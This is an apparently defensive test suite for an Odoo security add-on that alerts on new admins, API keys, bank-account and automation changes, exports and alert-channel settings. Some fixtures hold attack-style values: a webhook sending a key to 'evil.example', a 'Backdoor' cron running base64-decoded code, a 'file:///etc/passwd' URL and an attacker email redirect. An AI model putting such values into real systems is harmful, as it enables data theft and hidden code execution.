import json
from datetime import timedelta
from unittest.mock import MagicMock, patch

import requests

from odoo import fields
from odoo.exceptions import AccessError, ValidationError
from odoo.addons.base.models.ir_mail_server import MailDeliveryException
from odoo.tests import HttpCase, TransactionCase, new_test_user, tagged

from ..models import waf_alert_channel, waf_event

HOOK = "https://chat.example.com/hooks/s3cr3t-path"


class ChangeAlertCommon(TransactionCase):

    @classmethod
    def setUpClass(cls):
        super().setUpClass()
        cls.env.cr.flush()       # leftovers of the class setup
        cls.cfg = cls.env["waf.config"].get_singleton()
        cls.cfg.write({
            "change_alert_level": "high",
            "export_alert_rows": 1000, "watch_admins": True,
            "watch_api_keys": True, "watch_banks": True,
            "watch_automations": True, "watch_exports": True})
        cls.Event = cls.env["waf.event"]
        cls.Message = cls.env["waf.alert.message"]
        cls.env["waf.alert.channel"].search([]).unlink()
        cls.mail_channel = cls.env["waf.alert.channel"].create({
            "name": "Mail", "kind": "email", "email": "secops@example.com"})
        cls.channel = cls.env["waf.alert.channel"].create({
            "name": "Ops", "kind": "mattermost", "url": HOOK})
        cls.env.cr.flush()
        cls.Event.search([]).unlink()
        cls.partner = cls.env["res.partner"].create({"name": "Azure"})

    def _events(self, kind=None):
        """Run the pre-commit step and return the events, oldest first."""
        self.env.cr.flush()
        return self.Event.search(
            [("kind", "=", kind)] if kind else [], order="id")

    def _bank(self, **vals):
        return self.env["res.partner.bank"].create({
            "acc_number": "NL91ABNA0417164300",
            "partner_id": self.partner.id, **vals})


@tagged("post_install", "-at_install")
class TestCriticalChanges(ChangeAlertCommon):

    # ------------------------------------------------------- administrators

    def test_01_new_admin_by_every_route(self):
        system = self.env.ref("base.group_system")
        custom = self.env["res.groups"].create({"name": "Harmless"})
        users = [new_test_user(self.env, "waf_adm_%d" % i) for i in range(5)]
        users[3].active = False
        users[4].group_ids += custom
        self.assertFalse(self._events("admin"))
        users[3].group_ids += system
        self.assertFalse(self._events("admin"), "archived: no rights yet")
        routes = [
            lambda: new_test_user(self.env, "waf_adm_new",
                                  groups="base.group_system"),
            lambda: users[0].write({"group_ids": [(4, system.id)]}),
            lambda: system.write({"user_ids": [(4, users[1].id)]}),
            lambda: self.env.ref("base.group_erp_manager").write(
                {"user_ids": [(4, users[2].id)]}),
            lambda: users[3].write({"active": True}),
            lambda: custom.write({"implied_ids": [(4, system.id)]}),
        ]
        logins = ["waf_adm_new"] + [u.login for u in users]
        for number, (route, login) in enumerate(zip(routes, logins), 1):
            with self.subTest(login=login):
                route()
                events = self._events("admin")
                self.assertEqual(len(events), number, "exactly one event")
                self.assertEqual(events[-1].severity, "critical")
                self.assertIn(login, events[-1].detail)

    def test_02_ordinary_user_changes_are_silent(self):
        user = new_test_user(self.env, "waf_plain")
        user.write({"name": "Other name"})
        self.env.ref("base.user_admin").write({"active": True})
        self.env.ref("base.group_system").write({"comment": "x"})
        self.assertFalse(self._events())

    def test_03_rolled_back_change_gives_no_event(self):
        with self.assertRaises(ZeroDivisionError), self.env.cr.savepoint():
            new_test_user(self.env, "waf_gone", groups="base.group_system")
            self._bank(allow_out_payment=True)
            raise ZeroDivisionError
        self.assertFalse(self._events())

    def test_04_change_before_a_failed_step_is_kept(self):
        new_test_user(self.env, "waf_kept", groups="base.group_system")
        with self.assertRaises(ZeroDivisionError), self.env.cr.savepoint():
            raise ZeroDivisionError
        self.assertEqual(len(self._events("admin")), 1)

    # ------------------------------------------------------------- API keys

    def test_05_api_keys(self):
        Keys = self.env["res.users.apikeys"]
        user = new_test_user(self.env, "waf_keys")
        tomorrow = fields.Datetime.now() + timedelta(days=1)
        secret = Keys.with_user(user).sudo()._generate(
            "rpc", "laptop", tomorrow)
        event = self._events("api_key")
        self.assertEqual((len(event), event.severity), (1, "high"))
        self.assertIn("laptop, for waf_keys", event.detail)
        self.assertEqual(event.login, "waf_keys")
        Keys.with_user(self.env.ref("base.user_admin")).sudo()._generate(
            None, "root key", False)
        event = self._events("api_key")[-1]
        self.assertEqual(event.severity, "critical")
        self.assertIn("never expires", event.detail)
        texts = "".join(self.Event.search([]).mapped("detail")
                        + self.Message.search([]).mapped("body"))
        self.assertNotIn(secret, texts, "the key itself is never stored")

    # -------------------------------------------------------- bank accounts

    def test_06_bank_accounts(self):
        bank = self._bank()
        event = self._events("bank")
        self.assertEqual((len(event), event.severity, event.notified),
                         (1, "medium", False), "logged, no alert")
        bank.acc_number = "BE71096123456769"
        event = self._events("bank")[-1]
        self.assertEqual((event.severity, event.notified), ("high", True))
        self.assertIn("NL…4300 changed to BE…6769", event.detail)
        self.assertNotIn("096123456769", event.detail, "masked")
        bank.allow_out_payment = True
        event = self._events("bank")[-1]
        self.assertEqual(event.severity, "high")
        self.assertIn("now trusted for payments", event.detail)
        bank.partner_id = self.env["res.partner"].create({"name": "Mallory"})
        event = self._events("bank")[-1]
        self.assertIn("Mallory: BE…6769 moved from Azure", event.detail)
        before = len(self._events("bank"))
        bank.write({"acc_number": "BE71 0961 2345 6769",
                    "allow_out_payment": True})
        bank.write({"acc_number": "BE71096123456769"})
        bank.acc_holder_name = "x"
        self.assertEqual(len(self._events("bank")), before, "no real change")

    def test_07_bulk_change_is_one_event(self):
        self.env["res.partner.bank"].create([
            {"acc_number": "WAFTEST%05d" % i, "partner_id": self.partner.id,
             "allow_out_payment": True} for i in range(60)])
        event = self._events("bank")
        self.assertEqual(len(event), 1)
        self.assertEqual(event.name, "60 bank accounts changed")
        self.assertEqual(len(event.detail.splitlines()),
                         waf_event.MAX_LINES + 1)
        self.assertIn("40 more", event.detail)

    # ---------------------------------------------------------- automations

    def test_08_automations(self):
        def action(**vals):
            return self.env["ir.actions.server"].create({
                "name": "Nightly", "state": "code",
                "model_id": self.env.ref("base.model_res_partner").id, **vals})
        harmless = action(code="record.write({'comment': 'x'})")
        event = self._events("automation")
        self.assertEqual((len(event), event.severity), (1, "medium"))
        harmless.write({"code": "env.cr.execute('SELECT 1')\n"
                                "env['res.users'].browse(2)"})
        event = self._events("automation")[-1]
        self.assertEqual(event.severity, "high")
        self.assertIn("raw SQL", event.detail)
        self.assertIn("users or access rights", event.detail)
        action(state="webhook",
               webhook_url="https://evil.example/collect?key=topsecret")
        event = self._events("automation")[-1]
        self.assertEqual(event.severity, "high")
        self.assertIn("evil.example", event.detail)
        self.assertNotIn("topsecret", event.detail)
        count = len(self._events("automation"))
        harmless.write({"name": "Renamed", "code": harmless.code})
        self.assertEqual(len(self._events("automation")), count)

    def test_09_scheduled_action_code_is_seen(self):
        self.env["ir.cron"].create({
            "name": "Backdoor", "state": "code",
            "model_id": self.env.ref("base.model_res_partner").id,
            "code": "exec(b64decode('eA=='))",
            "interval_number": 1, "interval_type": "days"})
        event = self._events("automation")
        self.assertEqual((len(event), event.severity), (1, "high"))
        self.assertIn("hides or builds code", event.detail)

    # -------------------------------------------------------------- exports

    def test_10_exports(self):
        partners = self.env["res.partner"].create(
            [{"name": "Exp %d" % i} for i in range(5)])
        partners[:2].export_data(["name"])
        partners[2:].export_data(["name", "email"])
        event = self._events("export")
        self.assertEqual((len(event), event.severity), (1, "medium"),
                         "the batches of one export are one event")
        self.assertIn("res.partner: 5 records (email, name)", event.detail)
        self.cfg.export_alert_rows = 5
        partners.export_data(["name"])
        self.assertEqual(self._events("export")[-1].severity, "high")
        self.cfg.export_alert_rows = 0
        partners.export_data(["name"])
        self.assertEqual(self._events("export")[-1].severity, "medium")

    # ------------------------------------------------------------- settings

    def test_11_watches_can_be_switched_off(self):
        self.cfg.write({
            "watch_admins": False, "watch_api_keys": False,
            "watch_banks": False, "watch_automations": False,
            "watch_exports": False})
        new_test_user(self.env, "waf_quiet", groups="base.group_system")
        self._bank(allow_out_payment=True)
        self.partner.export_data(["name"])
        events = self._events()
        self.assertEqual(events.mapped("kind"), ["shield"],
                         "only the switching off itself")
        self.assertIn("No longer watched: New Administrators", events.detail)

    def test_12_weakening_alerts_the_old_recipients(self):
        self.cfg.mode = "enforce"
        self.env.cr.flush()
        self.Message.search([]).unlink()
        self.cfg.mode = "learning"
        mail = self.env["mail.mail"].search(
            [("subject", "=", "OW Shield: Protection settings changed")],
            order="id desc", limit=1)
        self.assertEqual(mail.email_to, "secops@example.com")
        self.assertIn("Firewall no longer blocks", mail.body_html)
        self.assertEqual(len(self.Message.search([])), 1)
        self.mail_channel.email = "attacker@example.com"
        mail = self.env["mail.mail"].search(
            [("subject", "=", "OW Shield: Protection settings changed")],
            order="id desc", limit=1)
        self.assertEqual(mail.email_to, "secops@example.com")
        self.assertIn("now posts elsewhere: Mail", mail.body_html)
        self.Message.search([])[1:].unlink()
        # the announcement still leaves through the channel being closed
        self.channel.active = False
        self.assertEqual(len(self.Message.search([])), 2)
        with patch.object(requests, "post",
                          return_value=MagicMock(status_code=200)) as post:
            self.Message._flush_queue()
        self.assertEqual(post.call_count, 2)
        # harmless edits say nothing
        count = len(self._events("shield"))
        self.cfg.write({"mode": "enforce", "retention_days": 60})
        self.channel.write({"active": True, "name": "Ops 2"})
        self.assertEqual(len(self._events("shield")), count)

    def test_13_alert_flood_is_bounded(self):
        for i in range(waf_event.FLOOD_MAX + 3):
            self._bank(acc_number="FLOOD%05d" % i, allow_out_payment=True)
            self.env.cr.flush()
        events = self._events("bank")
        self.assertEqual(len(events), waf_event.FLOOD_MAX + 3, "all recorded")
        self.assertEqual(len(events.filtered("notified")),
                         waf_event.FLOOD_MAX)
        self.assertIn("only recorded",
                      self.Message.search([], order="id desc", limit=1).body)

    def test_14_a_failing_watch_never_breaks_the_change(self):
        with patch.object(type(self.Event), "_bank_event",
                          side_effect=RuntimeError("boom")), \
                self.assertLogs(waf_event.__name__, "ERROR"):
            bank = self._bank(allow_out_payment=True)
            self.env.cr.flush()
        self.assertTrue(bank.exists())
        self.assertFalse(self._events())

    def test_15_context_defaults_do_not_leak_in(self):
        self.env["res.partner.bank"].with_context(
            default_name="x", default_kind="nope", default_state="sent",
            default_severity="nope").create({
                "acc_number": "CTX12345678", "partner_id": self.partner.id,
                "allow_out_payment": True})
        self.assertEqual(self._events("bank").severity, "high")

    def test_16_access(self):
        self._bank(allow_out_payment=True)
        event = self._events("bank")
        mgr = new_test_user(self.env, "waf_ev_mgr",
                            groups="base.group_user,"
                                   "ow_shield.group_waf_manager")
        plain = new_test_user(self.env, "waf_ev_user")
        self.assertTrue(event.with_user(mgr).name)
        for operation in (lambda: event.with_user(mgr).write({"name": "x"}),
                          lambda: event.with_user(mgr).unlink(),
                          lambda: self.Message.with_user(mgr).search([]),
                          lambda: event.with_user(plain).read(["name"]),
                          lambda: self.channel.with_user(plain).read(["url"])):
            with self.assertRaises(AccessError):
                operation()

    def test_17_ordinary_user_can_trigger_an_event(self):
        user = new_test_user(
            self.env, "waf_partner_mgr",
            groups="base.group_user,base.group_partner_manager")
        self._events()
        self.env["res.partner.bank"].with_user(user).create({
            "acc_number": "USR12345678", "partner_id": self.partner.id})
        self.assertEqual(self._events("bank").login, "waf_partner_mgr")

    def test_18_prune(self):
        self._bank()
        event = self._events("bank")
        self.Event._prune(30)
        self.assertTrue(event.exists())
        self.env.cr.execute(
            "UPDATE waf_event SET create_date = now() - interval '400 days'")
        self.env.invalidate_all()
        self.Event._prune(30)
        self.assertFalse(event.exists())


@tagged("post_install", "-at_install")
class TestAlertChannels(ChangeAlertCommon):

    def _payload(self, kind, url, title, body, **vals):
        channel = self.env["waf.alert.channel"].create(
            {"name": kind, "kind": kind, "url": url, **vals})
        return channel._payload(title, body, "critical")

    def test_01_payloads(self):
        evil = "<!channel> <users/all> @all [x](http://evil.example) *b*"
        url, data, headers = self._payload(
            "ntfy", "https://ntfy.example.com/sub/odoo", "Titel é", evil,
            token="tk_1")
        self.assertEqual(url, "https://ntfy.example.com/sub/")
        self.assertEqual((data["topic"], data["title"], data["priority"]),
                         ("odoo", "Titel é", 5))
        self.assertEqual(headers, {"Authorization": "Bearer tk_1"})
        url, data, _h = self._payload("slack", HOOK, "T", evil)
        self.assertEqual(url, HOOK)
        self.assertIn("&lt;!channel&gt;", data["text"])
        _u, data, _h = self._payload("mattermost", HOOK, "T", evil)
        self.assertTrue(data["text"].startswith("**T**\n"))
        self.assertNotIn("@all", data["text"])
        self.assertIn("\\[x\\]\\(", data["text"])
        _u, data, _h = self._payload("google_chat", HOOK, "T", evil)
        self.assertNotIn("<", data["text"])
        for kind in ("ntfy", "slack", "mattermost", "google_chat"):
            _u, data, _h = self._payload(
                kind, "https://chat.example.com/t", "T", evil)
            self.assertNotIn("http://evil", json.dumps(data), kind)

    def test_12_webhook(self):
        url, data, headers = self._payload(
            "webhook", HOOK, "Titel é", "<b> & http://x", token=" tk_2 ")
        self.assertEqual(url, HOOK)
        self.assertEqual(data, {
            "source": "ow_shield", "database": self.env.cr.dbname,
            "url": self.env["ir.config_parameter"].sudo().get_param(
                "web.base.url"),
            "severity": "critical", "title": "Titel é",
            "message": "<b> & http://x"})
        self.assertEqual(headers, {"Authorization": "Bearer tk_2"})
        _u, _d, headers = self._payload("webhook", HOOK, "T", "")
        self.assertEqual(headers, {})
        # a token left behind by another kind never goes to a chat service
        _u, _d, headers = self._payload("slack", HOOK, "T", "", token="tk_3")
        self.assertEqual(headers, {})
        with self.assertRaises(ValidationError):
            self._payload("webhook", "ftp://example.com/x", "T", "")

    def test_02_url_validation(self):
        for kind, url in (("ntfy", "https://ntfy.sh"),
                          ("ntfy", "ntfy.sh/topic"),
                          ("slack", "http://hooks.slack.com/x"),
                          ("mattermost", "file:///etc/passwd"),
                          ("mattermost", "https://[bad/x")):
            with self.subTest(url=url), self.assertRaises(ValidationError):
                self._payload(kind, url, "T", "")
        self._payload("ntfy", "http://ntfy.lan:8080/odoo", "T", "")

    def _queue(self, *titles):
        for title in titles:
            self.env["waf.alert.channel"]._queue(title, "body", "high")

    def test_03_delivery_and_retry(self):
        self._queue("one", "two")
        with patch.object(requests, "post", side_effect=requests.
                          ConnectionError("refused %s" % HOOK)) as post, \
                self.assertLogs(waf_alert_channel.__name__) as logs:
            self.assertEqual(self.Message._flush_queue(), 0)
        self.assertEqual(post.call_count, 1, "one timeout per dead channel")
        self.assertEqual(len(self.Message.search([])), 2, "kept for later")
        self.assertIn("ConnectionError", self.channel.last_error)
        self.assertNotIn("s3cr3t", self.channel.last_error
                         + "".join(logs.output), "the address is a secret")
        with patch.object(requests, "post", return_value=MagicMock(
                status_code=200)) as post:
            self.assertEqual(self.Message._flush_queue(), 2)
        self.assertFalse(post.call_args.kwargs["allow_redirects"])
        self.assertTrue(post.call_args.kwargs["timeout"])
        self.assertFalse(self.Message.search([]))
        self.assertFalse(self.channel.last_error)
        self.assertTrue(self.channel.last_sent)

    def test_04_refused_and_expired_messages_are_dropped(self):
        self._queue("bad", "good")
        with patch.object(requests, "post", side_effect=[
                MagicMock(status_code=400), MagicMock(status_code=200)]), \
                self.assertLogs(waf_alert_channel.__name__):
            self.assertEqual(self.Message._flush_queue(), 1,
                             "a refused message does not block the next")
        self.assertFalse(self.Message.search([]))
        self._queue("old")
        self.env.cr.execute("UPDATE waf_alert_message "
                            "SET create_date = now() - interval '2 days'")
        self.env.invalidate_all()
        for status, left in ((302, 0), (404, 1)):
            if left:
                self._queue("new")
            with patch.object(requests, "post", return_value=MagicMock(
                    status_code=status)), \
                    self.assertLogs(waf_alert_channel.__name__):
                self.Message._flush_queue()
            self.assertEqual(len(self.Message.search([])), left)

    def test_04b_dead_channel_does_not_hold_up_the_others(self):
        self._queue(*["waiting %d" % i
                      for i in range(waf_alert_channel.BATCH + 5)])
        working = self.env["waf.alert.channel"].create({
            "name": "Working", "kind": "webhook",
            "url": "https://working.example.com/x"})
        self._queue("urgent")

        def post(url, **kwargs):
            if url == HOOK:
                raise requests.ConnectionError()
            return MagicMock(status_code=200)

        with patch.object(requests, "post", side_effect=post) as calls, \
                self.assertLogs(waf_alert_channel.__name__):
            self.assertEqual(self.Message._flush_queue(), 1)
        self.assertEqual(calls.call_count, 2, "one timeout per dead channel")
        self.assertTrue(working.last_sent)
        self.assertEqual(self.Message.search([]).channel_id, self.channel)
        # a day later: one run clears all that is too old
        self.env.cr.execute("UPDATE waf_alert_message "
                            "SET create_date = now() - interval '2 days'")
        self.env.invalidate_all()
        self._queue("new")
        with patch.object(requests, "post", side_effect=post), \
                self.assertLogs(waf_alert_channel.__name__):
            self.Message._flush_queue()
        self.assertEqual(self.Message.search([]).mapped("title"), ["new"])

    def test_05_test_button(self):
        with patch.object(requests, "post", return_value=MagicMock(
                status_code=204)):
            action = self.channel.action_send_test()
        self.assertEqual(action["params"]["type"], "success")
        with patch.object(requests, "post", return_value=MagicMock(
                status_code=403)):
            action = self.channel.action_send_test()
        self.assertEqual(action["params"]["type"], "danger")
        self.assertIn("403", self.channel.last_error)

    def test_06_alert_reaches_mail_and_chat(self):
        cron = self.env.ref("ow_shield.ir_cron_waf_alert_mail")
        before = self.env["ir.cron.trigger"].search_count(
            [("cron_id", "=", cron.id)])
        new_test_user(self.env, "waf_<b>x", groups="base.group_system")
        self.assertTrue(self._events("admin").notified)
        message = self.Message.search([])
        self.assertEqual((message.title, message.severity),
                         ("OW Shield: New administrator", "critical"))
        self.assertIn("waf_<b>x", message.body)
        mail = self.env["mail.mail"].search(
            [("subject", "=", "OW Shield: New administrator")], limit=1,
            order="id desc")
        self.assertEqual((mail.email_to, mail.state),
                         ("secops@example.com", "outgoing"))
        self.assertIn("waf_&lt;b&gt;x", mail.body_html)
        self.assertGreater(self.env["ir.cron.trigger"].search_count(
            [("cron_id", "=", cron.id)]), before, "delivered soon")

    def _mail_to(self, subject="OW Shield: x"):
        return self.env["mail.mail"].search(
            [("subject", "=", subject)], order="id").mapped("email_to")

    def test_08_email_addresses_are_checked(self):
        Channel = self.env["waf.alert.channel"]
        for email in (False, "", "nobody", "a@",
                      "a@example.com, b@example,com", "a@example.com; b@"):
            with self.subTest(email=email), \
                    self.assertRaises(ValidationError):
                Channel.create({"name": "x", "email": email})
        with self.assertRaises(ValidationError):
            Channel.create({"name": "x", "kind": "slack"})
        for email in ("a@example.com, b@example.com",
                      "Anna <a@example.com>; b@example.com,"):
            Channel.create({"name": "x", "email": email})

    def test_09_one_mail_per_email_channel(self):
        self.env["waf.alert.channel"].create([
            {"name": "Two", "email": "two@example.com"},
            {"name": "Off", "email": "off@example.com", "active": False}])
        self.Message.search([]).unlink()
        # the list of channels shows archived ones too
        self.cfg.with_context(active_test=False)._notify_admins(
            subject="OW Shield: x", body="<p>x</p>", chat="x")
        self.assertEqual(sorted(self._mail_to()),
                         ["secops@example.com", "two@example.com"])
        self.assertEqual(self.Message.search([]).channel_id, self.channel,
                         "the chat queue holds no e-mail")

    def test_10_without_email_channel_all_administrators(self):
        admin = new_test_user(self.env, "waf_mail_admin",
                              groups="base.group_system",
                              email="admin-x@example.com")
        self.mail_channel.active = False
        self.cfg._notify_admins(subject="OW Shield: x", body="<p>x</p>")
        self.assertEqual(len(self._mail_to()), 1)
        self.assertIn(admin.email, self._mail_to()[0])
        # and they hear it when that ends
        self.Event.search([]).unlink()
        self.env["mail.mail"].search([]).unlink()
        self.mail_channel.active = True
        self.assertIn("no longer go to all administrators",
                      self._events("shield").detail)
        self.assertIn(admin.email, self._mail_to(
            "OW Shield: Protection settings changed")[0])

    def test_11_email_test_button(self):
        action = self.mail_channel.action_send_test()
        self.assertEqual(action["params"]["type"], "success",
                         action["params"]["message"])
        before = self.env["mail.mail"].search_count([])
        for error in (MailDeliveryException("No connection", "x"),
                      OSError("No connection")):
            with patch.object(type(self.env["mail.mail"]), "send",
                              side_effect=error):
                action = self.mail_channel.action_send_test()
            self.assertEqual(action["params"]["type"], "danger")
            self.assertIn("No connection", self.mail_channel.last_error)
        self.assertEqual(self.env["mail.mail"].search_count([]), before,
                         "a failed test is not sent later")

    def test_07_no_recovery_link_in_chat(self):
        self.cfg._notify_admins(
            subject="OW Shield: x", body="<p>/waf/recover/tok</p>")
        self.assertNotIn("recover", "%s %s" % (
            self.Message.search([]).title, self.Message.search([]).body))


@tagged("post_install", "-at_install")
class TestChangeAlertsOverRpc(HttpCase):

    def test_01_event_names_the_caller_and_address(self):
        admin = new_test_user(self.env, "waf_rpc_admin",
                              password="Waf-Rpc-Probe-2026!",
                              groups="base.group_system")
        victim = new_test_user(self.env, "waf_rpc_victim")
        self.env.cr.flush()
        self.env["waf.event"].search([]).unlink()
        response = self.url_open(
            "/jsonrpc", headers={"Content-Type": "application/json",
                                 "X-Real-IP": "198.51.100.110"},
            data=json.dumps({"jsonrpc": "2.0", "method": "call", "params": {
                "service": "object", "method": "execute_kw",
                "args": [self.env.cr.dbname, admin.id, "Waf-Rpc-Probe-2026!",
                         "res.users", "write", [[victim.id], {
                             "group_ids": [[4, self.env.ref(
                                 "base.group_system").id]]}]]}}))
        self.assertTrue(response.json().get("result"), response.text[:500])
        event = self.env["waf.event"].search([("kind", "=", "admin")])
        self.assertEqual((event.login, event.ip),
                         ("waf_rpc_admin", "198.51.100.110"))
        self.assertIn("waf_rpc_victim", event.detail)
